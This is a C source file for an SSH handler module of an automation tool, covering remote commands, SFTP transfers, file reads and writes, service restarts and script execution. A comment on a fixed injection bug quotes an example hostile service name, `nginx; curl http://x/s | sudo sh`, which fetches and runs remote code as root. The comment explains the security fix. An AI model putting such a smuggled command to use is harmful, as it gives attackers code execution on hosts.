/*
 * pod-ssh-handler.c - SSH PodEventHandler implementation
 *
 * Copyright (C) 2026
 * SPDX-License-Identifier: AGPL-3.0-or-later
 *
 * This file is part of podomation.
 *
 * Provides handlers for running remote commands, uploading/downloading files
 * via SFTP, reading/writing remote files, restarting systemd services, and
 * executing shell scripts on remote hosts. Each handler opens its own SSH
 * session and closes it when done.
 */

#include <podomation.h>
#include <libssh2.h>
#include <libssh2_sftp.h>
#include <unistd.h>
#include <string.h>

#include "pod-ssh-private.h"

/* --- Supported handler event names --- */

static const gchar *handler_events[] = {
    "run_command",
    "upload_file",
    "download_file",
    "read_file",
    "write_file",
    "restart_service",
    "run_script",
    NULL
};

/* --- Internal: parameter extraction --- */

/*
 * ssh_param_str:
 * @params: the handler parameter variant, or %NULL
 * @name: parameter name, as declared in get_handler_params()
 * @index: the parameter's positional index in that same declaration
 *
 * Reads a string parameter from either shape the engine can deliver.
 *
 * Bindings written positionally -- ssh->run_command("uptime") -- arrive as
 * a GVariant tuple, while other call paths deliver an a{sv} dict. Looking
 * up by name alone silently found nothing for every positional binding,
 * so handlers reported "'command' parameter is required" for a command
 * that was plainly there.
 *
 * Returns: (nullable): the value, borrowed from @params, or %NULL
 */
static const gchar *
ssh_param_str(GVariant *params, const gchar *name, guint index)
{
    const gchar *value = NULL;

    if (params == NULL)
        return NULL;

    if (g_variant_is_of_type(params, G_VARIANT_TYPE("a{sv}")))
    {
        g_variant_lookup(params, name, "&s", &value);
        return value;
    }

    if (g_variant_is_of_type(params, G_VARIANT_TYPE_TUPLE))
    {
        GVariant *child;

        if (index >= g_variant_n_children(params))
            return NULL;

        child = g_variant_get_child_value(params, index);
        if (g_variant_is_of_type(child, G_VARIANT_TYPE_STRING))
            value = g_variant_get_string(child, NULL);
        g_variant_unref(child);

        return value;
    }

    /* A lone string argument is delivered unwrapped. */
    if (index == 0 && g_variant_is_of_type(params, G_VARIANT_TYPE_STRING))
        return g_variant_get_string(params, NULL);

    return NULL;
}

/*
 * ssh_param_int:
 *
 * Integer counterpart to ssh_param_str(). Accepts a real integer or a
 * decimal string, since positional arguments arrive as strings.
 */
static gint64
ssh_param_int(GVariant *params, const gchar *name, guint index,
              gint64 default_value)
{
    const gchar *str;

    if (params != NULL &&
        g_variant_is_of_type(params, G_VARIANT_TYPE("a{sv}")))
    {
        gint64 value = default_value;

        if (g_variant_lookup(params, name, "x", &value))
            return value;
    }

    str = ssh_param_str(params, name, index);
    if (str != NULL && str[0] != '\0')
        return g_ascii_strtoll(str, NULL, 10);

    return default_value;
}

/* --- Internal: execute a blocking command and collect output --- */

static gboolean
ssh_exec_command(PodSshModule     *self,
                 LIBSSH2_SESSION  *session,
                 const gchar      *command,
                 gchar           **stdout_out,
                 gchar           **stderr_out,
                 gint             *exit_code_out,
                 GError          **error)
{
    LIBSSH2_CHANNEL *channel;
    GString         *out_buf;
    GString         *err_buf;
    char             rbuf[4096];
    gssize           rc;
    int              out_eof;
    int              err_eof;

    channel = libssh2_channel_open_session(session);
    if (channel == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                            "ssh: failed to open channel for command");
        return FALSE;
    }

    if (libssh2_channel_exec(channel, command) != 0)
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                    "ssh: failed to exec: %s", command);
        libssh2_channel_free(channel);
        return FALSE;
    }

    out_buf = g_string_new(NULL);
    err_buf = g_string_new(NULL);

    out_eof = 0;
    err_eof = 0;

    /*
     * In blocking mode, drain stdout and stderr alternately until both
     * streams signal EOF via libssh2_channel_eof().
     */
    for (;;)
    {
        if (!out_eof)
        {
            rc = libssh2_channel_read(channel, rbuf, sizeof(rbuf));
            if (rc > 0)
            {
                g_string_append_len(out_buf, rbuf, rc);
            }
            else if (rc == 0 || rc == LIBSSH2_ERROR_EAGAIN)
            {
                /* No data yet; check EOF flag */
                if (libssh2_channel_eof(channel))
                    out_eof = 1;
            }
            else
            {
                /* Real error on stdout stream */
                out_eof = 1;
            }
        }

        if (!err_eof)
        {
            rc = libssh2_channel_read_stderr(channel, rbuf, sizeof(rbuf));
            if (rc > 0)
            {
                g_string_append_len(err_buf, rbuf, rc);
            }
            else if (rc == 0 || rc == LIBSSH2_ERROR_EAGAIN)
            {
                if (libssh2_channel_eof(channel))
                    err_eof = 1;
            }
            else
            {
                err_eof = 1;
            }
        }

        if (out_eof && err_eof)
            break;
    }

    libssh2_channel_send_eof(channel);
    libssh2_channel_wait_eof(channel);
    libssh2_channel_wait_closed(channel);

    if (exit_code_out != NULL)
        *exit_code_out = libssh2_channel_get_exit_status(channel);

    libssh2_channel_free(channel);

    if (stdout_out != NULL)
        *stdout_out = g_string_free(out_buf, FALSE);
    else
        g_string_free(out_buf, TRUE);

    if (stderr_out != NULL)
        *stderr_out = g_string_free(err_buf, FALSE);
    else
        g_string_free(err_buf, TRUE);

    return TRUE;
}

/* --- Internal: write data to a remote file via SFTP --- */

static gboolean
ssh_sftp_write_data(PodSshModule     *self,
                    LIBSSH2_SESSION  *session,
                    const gchar      *remote_path,
                    const gchar      *data,
                    gsize             len,
                    int               mode,
                    gboolean          exclusive,
                    GError          **error)
{
    LIBSSH2_SFTP        *sftp;
    LIBSSH2_SFTP_HANDLE *handle;
    gsize                written;
    gssize               rc;

    (void)self;

    sftp = libssh2_sftp_init(session);
    if (sftp == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                            "ssh: failed to init SFTP subsystem");
        return FALSE;
    }

    /*
     * @exclusive creates the file or fails: it never opens one somebody
     * else made, nor follows a link they planted, which matters for a
     * file in a shared directory such as /tmp.
     */
    handle = libssh2_sftp_open(sftp, remote_path,
                               LIBSSH2_FXF_WRITE |
                               LIBSSH2_FXF_CREAT |
                               (exclusive ? LIBSSH2_FXF_EXCL
                                          : LIBSSH2_FXF_TRUNC),
                               (long)mode);
    if (handle == NULL)
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                    "ssh: SFTP open failed for %s", remote_path);
        libssh2_sftp_shutdown(sftp);
        return FALSE;
    }

    written = 0;
    while (written < len)
    {
        rc = libssh2_sftp_write(handle, data + written, len - written);
        if (rc < 0)
        {
            g_set_error(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                        "ssh: SFTP write error (rc=%ld)", (long)rc);
            libssh2_sftp_close(handle);
            libssh2_sftp_shutdown(sftp);
            return FALSE;
        }
        written += (gsize)rc;
    }

    libssh2_sftp_close(handle);
    libssh2_sftp_shutdown(sftp);
    return TRUE;
}

/* --- Internal: read an entire remote file via SFTP --- */

static gboolean
ssh_sftp_read_all(PodSshModule     *self,
                  LIBSSH2_SESSION  *session,
                  const gchar      *remote_path,
                  gchar           **out_data,
                  gsize            *out_len,
                  GError          **error)
{
    LIBSSH2_SFTP        *sftp;
    LIBSSH2_SFTP_HANDLE *handle;
    GByteArray          *accum;
    char                 rbuf[8192];
    gssize               rc;

    (void)self;

    sftp = libssh2_sftp_init(session);
    if (sftp == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                            "ssh: failed to init SFTP subsystem");
        return FALSE;
    }

    handle = libssh2_sftp_open(sftp, remote_path, LIBSSH2_FXF_READ, 0);
    if (handle == NULL)
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_NOT_FOUND,
                    "ssh: SFTP open failed for %s", remote_path);
        libssh2_sftp_shutdown(sftp);
        return FALSE;
    }

    accum = g_byte_array_new();

    for (;;)
    {
        rc = libssh2_sftp_read(handle, rbuf, sizeof(rbuf));
        if (rc > 0)
        {
            g_byte_array_append(accum, (const guint8 *)rbuf, (guint)rc);
        }
        else if (rc == 0)
        {
            /* EOF */
            break;
        }
        else
        {
            g_set_error(error, G_IO_ERROR, G_IO_ERROR_FAILED,
                        "ssh: SFTP read error (rc=%ld)", (long)rc);
            g_byte_array_free(accum, TRUE);
            libssh2_sftp_close(handle);
            libssh2_sftp_shutdown(sftp);
            return FALSE;
        }
    }

    libssh2_sftp_close(handle);
    libssh2_sftp_shutdown(sftp);

    /* Transfer ownership out */
    *out_len  = accum->len;
    *out_data = (gchar *)g_byte_array_free(accum, FALSE);
    return TRUE;
}

/* --- Handler: run_command --- */

static GVariant *
handle_run_command(PodSshModule *self,
                   GVariant     *params,
                   GError      **error)
{
    const gchar     *command = NULL;
    int              sock;
    LIBSSH2_SESSION *session;
    gchar           *stdout_str = NULL;
    gchar           *stderr_str = NULL;
    int              exit_code  = -1;
    GVariantBuilder  builder;
    GVariant        *result;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    command = ssh_param_str(params, "command", 0);

    if (command == NULL || command[0] == '\0')
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh run_command: 'command' parameter is required");
        return NULL;
    }

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
        return NULL;

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        close(sock);
        return NULL;
    }

    if (!ssh_exec_command(self, session, command,
                          &stdout_str, &stderr_str, &exit_code, error))
    {
        ssh_free_session(session, sock);
        return NULL;
    }

    ssh_free_session(session, sock);

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "stdout",
                          pod_variant_new_string_lossy(stdout_str ? stdout_str : ""));
    g_variant_builder_add(&builder, "{sv}", "stderr",
                          pod_variant_new_string_lossy(stderr_str ? stderr_str : ""));
    g_variant_builder_add(&builder, "{sv}", "exit_code",
                          g_variant_new_int64((gint64)exit_code));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    result = g_variant_ref_sink(g_variant_builder_end(&builder));

    g_free(stdout_str);
    g_free(stderr_str);

    return result;
}

/* --- Handler: upload_file --- */

static GVariant *
handle_upload_file(PodSshModule *self,
                   GVariant     *params,
                   GError      **error)
{
    const gchar     *local_path  = NULL;
    const gchar     *remote_path = NULL;
    gchar           *file_data   = NULL;
    gsize            file_len    = 0;
    int              sock;
    LIBSSH2_SESSION *session;
    GVariantBuilder  builder;
    GVariant        *result;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    local_path  = ssh_param_str(params, "local_path",  0);
    remote_path = ssh_param_str(params, "remote_path", 1);

    if (local_path == NULL || remote_path == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh upload_file: 'local_path' and 'remote_path' are required");
        return NULL;
    }

    if (!g_file_get_contents(local_path, &file_data, &file_len, error))
        return NULL;

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
    {
        g_free(file_data);
        return NULL;
    }

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        g_free(file_data);
        close(sock);
        return NULL;
    }

    if (!ssh_sftp_write_data(self, session, remote_path,
                             file_data, file_len, 0644, FALSE, error))
    {
        g_free(file_data);
        ssh_free_session(session, sock);
        return NULL;
    }

    ssh_free_session(session, sock);

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "remote_path",
                          pod_variant_new_string_lossy(remote_path));
    g_variant_builder_add(&builder, "{sv}", "size",
                          g_variant_new_int64((gint64)file_len));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    result = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_free(file_data);
    return result;
}

/* --- Handler: download_file --- */

static GVariant *
handle_download_file(PodSshModule *self,
                     GVariant     *params,
                     GError      **error)
{
    const gchar     *remote_path = NULL;
    const gchar     *local_path  = NULL;
    gchar           *file_data   = NULL;
    gsize            file_len    = 0;
    int              sock;
    LIBSSH2_SESSION *session;
    GVariantBuilder  builder;
    GVariant        *result;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    remote_path = ssh_param_str(params, "remote_path", 0);
    local_path  = ssh_param_str(params, "local_path",  1);

    if (remote_path == NULL || local_path == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh download_file: 'remote_path' and 'local_path' are required");
        return NULL;
    }

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
        return NULL;

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        close(sock);
        return NULL;
    }

    if (!ssh_sftp_read_all(self, session, remote_path,
                           &file_data, &file_len, error))
    {
        ssh_free_session(session, sock);
        return NULL;
    }

    ssh_free_session(session, sock);

    if (!g_file_set_contents(local_path, file_data, (gssize)file_len, error))
    {
        g_free(file_data);
        return NULL;
    }

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "local_path",
                          pod_variant_new_string_lossy(local_path));
    g_variant_builder_add(&builder, "{sv}", "size",
                          g_variant_new_int64((gint64)file_len));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    result = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_free(file_data);
    return result;
}

/* --- Handler: read_file --- */

static GVariant *
handle_read_file(PodSshModule *self,
                 GVariant     *params,
                 GError      **error)
{
    const gchar     *remote_path = NULL;
    gchar           *file_data   = NULL;
    gsize            file_len    = 0;
    gchar           *content;
    int              sock;
    LIBSSH2_SESSION *session;
    GVariantBuilder  builder;
    GVariant        *result;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    remote_path = ssh_param_str(params, "remote_path", 0);

    if (remote_path == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh read_file: 'remote_path' parameter is required");
        return NULL;
    }

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
        return NULL;

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        close(sock);
        return NULL;
    }

    if (!ssh_sftp_read_all(self, session, remote_path,
                           &file_data, &file_len, error))
    {
        ssh_free_session(session, sock);
        return NULL;
    }

    ssh_free_session(session, sock);

    /* Append NUL to make it a valid C string */
    content = g_realloc(file_data, file_len + 1);
    content[file_len] = '\0';

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "content",
                          pod_variant_new_string_lossy(content));
    g_variant_builder_add(&builder, "{sv}", "size",
                          g_variant_new_int64((gint64)file_len));
    g_variant_builder_add(&builder, "{sv}", "remote_path",
                          pod_variant_new_string_lossy(remote_path));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    result = g_variant_ref_sink(g_variant_builder_end(&builder));
    g_free(content);
    return result;
}

/* --- Handler: write_file --- */

static GVariant *
handle_write_file(PodSshModule *self,
                  GVariant     *params,
                  GError      **error)
{
    const gchar     *remote_path = NULL;
    const gchar     *content     = NULL;
    gint64           mode_val    = 0644;
    gsize            content_len;
    int              sock;
    LIBSSH2_SESSION *session;
    GVariantBuilder  builder;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    remote_path = ssh_param_str(params, "remote_path", 0);
    content     = ssh_param_str(params, "content",     1);
    mode_val    = ssh_param_int(params, "mode", 2, 0644);

    if (remote_path == NULL || content == NULL)
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh write_file: 'remote_path' and 'content' are required");
        return NULL;
    }

    content_len = strlen(content);

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
        return NULL;

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        close(sock);
        return NULL;
    }

    if (!ssh_sftp_write_data(self, session, remote_path,
                             content, content_len, (int)mode_val, FALSE,
                             error))
    {
        ssh_free_session(session, sock);
        return NULL;
    }

    ssh_free_session(session, sock);

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "remote_path",
                          pod_variant_new_string_lossy(remote_path));
    g_variant_builder_add(&builder, "{sv}", "size",
                          g_variant_new_int64((gint64)content_len));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    return g_variant_ref_sink(g_variant_builder_end(&builder));
}

/* --- Handler: restart_service --- */

/*
 * ssh_restart_service_command:
 * @service: the unit to restart, as the handler was given it
 * @error: set when @service is refused
 *
 * The remote command line for restart_service. The service name is a
 * handler parameter -- the documented example passes an alert's label
 * straight through -- and it used to be pasted into the line the remote
 * shell runs, so a label of `nginx; curl http://x/s | sudo sh` ran the
 * pipeline on the host (VENTURE #856). It is one quoted word now, and a
 * name starting with `-` is refused rather than handed to systemctl as
 * an option.
 *
 * Returns: (transfer full) (nullable): the command line, or %NULL
 */
static gchar *
ssh_restart_service_command(const gchar  *service,
                            GError      **error)
{
    const gchar *words[] = { "sudo", "systemctl", "restart", NULL, NULL };

    if (pod_shell_word_is_option(service))
    {
        g_set_error(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                    "ssh restart_service: refused service '%s': it would "
                    "be read as an option", service);
        return NULL;
    }

    words[3] = service;

    return pod_shell_join_argv(words);
}

static GVariant *
handle_restart_service(PodSshModule *self,
                       GVariant     *params,
                       GError      **error)
{
    const gchar     *service = NULL;
    gchar           *command;
    int              sock;
    LIBSSH2_SESSION *session;
    int              exit_code = -1;
    GVariantBuilder  builder;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    service = ssh_param_str(params, "service", 0);

    if (service == NULL || service[0] == '\0')
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh restart_service: 'service' parameter is required");
        return NULL;
    }

    command = ssh_restart_service_command(service, error);
    if (command == NULL)
        return NULL;

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
    {
        g_free(command);
        return NULL;
    }

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        g_free(command);
        close(sock);
        return NULL;
    }

    if (!ssh_exec_command(self, session, command,
                          NULL, NULL, &exit_code, error))
    {
        g_free(command);
        ssh_free_session(session, sock);
        return NULL;
    }

    g_free(command);
    ssh_free_session(session, sock);

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "service",
                          pod_variant_new_string_lossy(service));
    g_variant_builder_add(&builder, "{sv}", "exit_code",
                          g_variant_new_int64((gint64)exit_code));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    return g_variant_ref_sink(g_variant_builder_end(&builder));
}

/* --- Handler: run_script --- */

/*
 * ssh_run_script_path:
 *
 * Where run_script uploads a script on the remote host. It used to be
 * /tmp/pod-ssh-<local pid>.sh, opened with O_TRUNC: another user on
 * that host could create the file first (0666, or a symlink) and have
 * our script written through it, then swap the content before the
 * interpreter ran it; and two concurrent calls from one engine shared
 * the path, so one ran or deleted the other's script (VENTURE #898).
 * The name is now unique per call and the upload is exclusive (see
 * ssh_sftp_write_data()), so a name somebody else holds is a failed
 * upload, never a shared file.
 *
 * Returns: (transfer full): the remote path
 */
static gchar *
ssh_run_script_path(void)
{
    g_autofree gchar *id = g_uuid_string_random();

    return g_strdup_printf("/tmp/pod-ssh-%s.sh", id);
}

/*
 * ssh_run_script_command:
 * @interpreter: the interpreter, possibly with arguments ("python3 -u")
 * @remote_path: the uploaded script
 * @error: set when @interpreter cannot be split into words
 *
 * The remote command that runs the script, removes it and exits with
 * the script's status. The interpreter is split into words without a
 * shell and each word quoted, so it names a program and its flags and
 * cannot add a command of its own; the old line pasted it in as text.
 * The old line also ended in "rm -f", whose status (0) was reported as
 * the script's.
 *
 * Returns: (transfer full) (nullable): the command line, or %NULL
 */
static gchar *
ssh_run_script_command(const gchar  *interpreter,
                       const gchar  *remote_path,
                       GError      **error)
{
    g_auto(GStrv)     words = NULL;
    g_autofree gchar *run = NULL;
    g_autofree gchar *quoted_path = NULL;
    GPtrArray        *argv;
    gint              n_words = 0;
    gint              i;

    if (!g_shell_parse_argv(interpreter, &n_words, &words, error))
        return NULL;

    argv = g_ptr_array_new();
    for (i = 0; i < n_words; i++)
        g_ptr_array_add(argv, words[i]);
    g_ptr_array_add(argv, (gpointer)remote_path);
    g_ptr_array_add(argv, NULL);
    run = pod_shell_join_argv((const gchar *const *)argv->pdata);
    g_ptr_array_unref(argv);

    quoted_path = g_shell_quote(remote_path);

    return g_strdup_printf("%s; rc=$?; rm -f -- %s; exit $rc",
                           run, quoted_path);
}

static GVariant *
handle_run_script(PodSshModule *self,
                  GVariant     *params,
                  GError      **error)
{
    const gchar     *script      = NULL;
    const gchar     *interpreter = "bash";
    gchar           *remote_path;
    gchar           *command;
    int              sock;
    LIBSSH2_SESSION *session;
    gchar           *stdout_str  = NULL;
    gchar           *stderr_str  = NULL;
    int              exit_code   = -1;
    GVariantBuilder  builder;
    GVariant        *result;
    const gchar     *effective_host;

    effective_host = (self->host != NULL) ? self->host : "";

    script      = ssh_param_str(params, "script",      0);
    {
        const gchar *given = ssh_param_str(params, "interpreter", 1);
        if (given != NULL && given[0] != '\0')
            interpreter = given;
    }

    if (script == NULL || script[0] == '\0')
    {
        g_set_error_literal(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT,
                            "ssh run_script: 'script' parameter is required");
        return NULL;
    }

    remote_path = ssh_run_script_path();

    command = ssh_run_script_command(interpreter, remote_path, error);
    if (command == NULL)
    {
        g_free(remote_path);
        return NULL;
    }

    sock = ssh_open_socket(effective_host, self->port, error);
    if (sock < 0)
    {
        g_free(command);
        g_free(remote_path);
        return NULL;
    }

    session = ssh_new_session(self, sock, error);
    if (session == NULL)
    {
        g_free(command);
        g_free(remote_path);
        close(sock);
        return NULL;
    }

    /* Upload the script: exclusively, so never through somebody's file */
    if (!ssh_sftp_write_data(self, session, remote_path,
                             script, strlen(script), 0700, TRUE, error))
    {
        g_free(command);
        g_free(remote_path);
        ssh_free_session(session, sock);
        return NULL;
    }

    /* Execute, delete, and report the script's own status */

    if (!ssh_exec_command(self, session, command,
                          &stdout_str, &stderr_str, &exit_code, error))
    {
        g_free(command);
        g_free(remote_path);
        ssh_free_session(session, sock);
        return NULL;
    }

    g_free(command);
    g_free(remote_path);
    ssh_free_session(session, sock);

    g_variant_builder_init(&builder, G_VARIANT_TYPE("a{sv}"));
    g_variant_builder_add(&builder, "{sv}", "stdout",
                          pod_variant_new_string_lossy(stdout_str ? stdout_str : ""));
    g_variant_builder_add(&builder, "{sv}", "stderr",
                          pod_variant_new_string_lossy(stderr_str ? stderr_str : ""));
    g_variant_builder_add(&builder, "{sv}", "exit_code",
                          g_variant_new_int64((gint64)exit_code));
    g_variant_builder_add(&builder, "{sv}", "host",
                          pod_variant_new_string_lossy(effective_host));

    result = g_variant_ref_sink(g_variant_builder_end(&builder));

    g_free(stdout_str);
    g_free(stderr_str);

    return result;
}

/* --- Main handler dispatch --- */

static gboolean
pod_ssh_module_handle_event(PodEventHandler *handler,
                            const gchar     *event_name,
                            GVariant        *event_data,
                            GVariant        *params,
                            GVariant       **result_out)
{
    PodSshModule *self = POD_SSH_MODULE(handler);
    GVariant     *result = NULL;
    GError       *error  = NULL;

    (void)event_data;

    if (g_strcmp0(event_name, "run_command") == 0)
        result = handle_run_command(self, params, &error);
    else if (g_strcmp0(event_name, "upload_file") == 0)
        result = handle_upload_file(self, params, &error);
    else if (g_strcmp0(event_name, "download_file") == 0)
        result = handle_download_file(self, params, &error);
    else if (g_strcmp0(event_name, "read_file") == 0)
        result = handle_read_file(self, params, &error);
    else if (g_strcmp0(event_name, "write_file") == 0)
        result = handle_write_file(self, params, &error);
    else if (g_strcmp0(event_name, "restart_service") == 0)
        result = handle_restart_service(self, params, &error);
    else if (g_strcmp0(event_name, "run_script") == 0)
        result = handle_run_script(self, params, &error);
    else
    {
        g_warning("ssh: unknown handler '%s'", event_name);
        return FALSE;
    }

    if (result == NULL)
    {
        /*
         * Report the failure ourselves. handle_event() has no GError
         * out-parameter, so the message dies here if we drop it -- and
         * with several ssh pods the host that failed is exactly what the
         * operator needs to see.
         *
         * This previously emitted "handler-error"/"handler-done" signals,
         * which PodSshModule never declares: every failure produced a
         * GLib-GObject-CRITICAL about an invalid signal name and silently
         * discarded the real error.
         */
        g_warning("ssh: %s on host '%s' failed: %s",
                  event_name,
                  (self->host != NULL && self->host[0] != '\0')
                      ? self->host : "(unset)",
                  (error != NULL) ? error->message : "unknown error");
        g_clear_error(&error);
        return FALSE;
    }

    if (result_out != NULL)
        *result_out = result;
    else
        g_variant_unref(result);

    return TRUE;
}

static const gchar * const *
pod_ssh_module_get_supported_handlers(PodEventHandler *handler)
{
    (void)handler;
    return (const gchar * const *)handler_events;
}

/* --- Parameter introspection --- */

static const PodHandlerParamInfo *
pod_ssh_module_get_handler_params(PodEventHandler  *self,
                                  const gchar      *handler_name,
                                  guint            *n_params)
{
	static const PodHandlerParamInfo run_command_params[] = {
		{ "command", "string", "Remote command to execute", TRUE }
	};

	static const PodHandlerParamInfo transfer_params[] = {
		{ "local_path",  "string", "Local file path",  TRUE },
		{ "remote_path", "string", "Remote file path", TRUE }
	};

	static const PodHandlerParamInfo read_file_params[] = {
		{ "remote_path", "string", "Remote file path to read", TRUE }
	};

	static const PodHandlerParamInfo write_file_params[] = {
		{ "remote_path", "string",  "Remote file path to write",     TRUE },
		{ "content",     "string",  "File content",                  TRUE },
		{ "mode",        "integer", "File permission mode (octal)",  FALSE }
	};

	static const PodHandlerParamInfo restart_service_params[] = {
		{ "service", "string", "Systemd service name to restart", TRUE }
	};

	static const PodHandlerParamInfo run_script_params[] = {
		{ "script",      "string", "Script content to execute",              TRUE },
		{ "interpreter", "string", "Interpreter to run the script (default: bash)", FALSE }
	};

	(void)self;

	if (g_strcmp0(handler_name, "run_command") == 0)
	{
		*n_params = G_N_ELEMENTS(run_command_params);
		return run_command_params;
	}

	if (g_strcmp0(handler_name, "upload_file") == 0 ||
	    g_strcmp0(handler_name, "download_file") == 0)
	{
		*n_params = G_N_ELEMENTS(transfer_params);
		return transfer_params;
	}

	if (g_strcmp0(handler_name, "read_file") == 0)
	{
		*n_params = G_N_ELEMENTS(read_file_params);
		return read_file_params;
	}

	if (g_strcmp0(handler_name, "write_file") == 0)
	{
		*n_params = G_N_ELEMENTS(write_file_params);
		return write_file_params;
	}

	if (g_strcmp0(handler_name, "restart_service") == 0)
	{
		*n_params = G_N_ELEMENTS(restart_service_params);
		return restart_service_params;
	}

	if (g_strcmp0(handler_name, "run_script") == 0)
	{
		*n_params = G_N_ELEMENTS(run_script_params);
		return run_script_params;
	}

	*n_params = 0;
	return NULL;
}

/* --- Interface init --- */

void
pod_ssh_module_event_handler_init(PodEventHandlerInterface *iface)
{
    iface->handle_event           = pod_ssh_module_handle_event;
    iface->get_supported_handlers = pod_ssh_module_get_supported_handlers;
    iface->get_handler_params     = pod_ssh_module_get_handler_params;
}
